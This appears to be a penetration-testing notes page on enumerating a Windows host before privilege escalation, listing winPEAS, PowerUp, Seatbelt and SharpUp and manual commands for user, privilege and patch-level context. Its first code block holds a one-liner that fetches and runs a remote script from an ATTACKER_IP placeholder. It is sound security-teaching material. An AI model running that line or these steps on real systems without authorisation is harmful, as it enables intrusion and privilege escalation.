---
title: Enumeration
description: Automated enumeration tools, then the system, user, privilege and patch-level context to collect before choosing an exploit.
status: needs-review
origin: privilege-escalation/windows-privesc.md §1–2
related:
  - windows-privilege-escalation/token-privileges
  - windows-privilege-escalation/services
sources:
  - peass-ng
---

## Automated enumeration

```text
PS> IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER_IP/winPEAS.ps1')
C:\> winPEASx64.exe
PS> .\PowerUp.ps1; Invoke-AllChecks
PS> .\Seatbelt.exe -group=all
PS> .\SharpUp.exe audit
C:\> accesschk.exe /accepteula      # sysinternals, used throughout below
```

> [!WARNING]
> **Needs review:** running `.\PowerUp.ps1` executes the script in its own scope, so the
> functions it defines, including `Invoke-AllChecks`, are gone when it
> returns. Dot-source it first (`. .\PowerUp.ps1`) or import it as a module.

## System / user context

```text
whoami /all                          # groups + PRIVILEGES (critical)
whoami /priv
systeminfo
hostname
echo %USERNAME% %USERDOMAIN%
net user; net user %USERNAME%
net localgroup; net localgroup administrators
query user; qwinsta
set                                  # environment
wmic qfe get Caption,Description,HotFixID,InstalledOn   # patch level for kernel exploits
cmd /c ver
[System.Environment]::OSVersion.Version
```
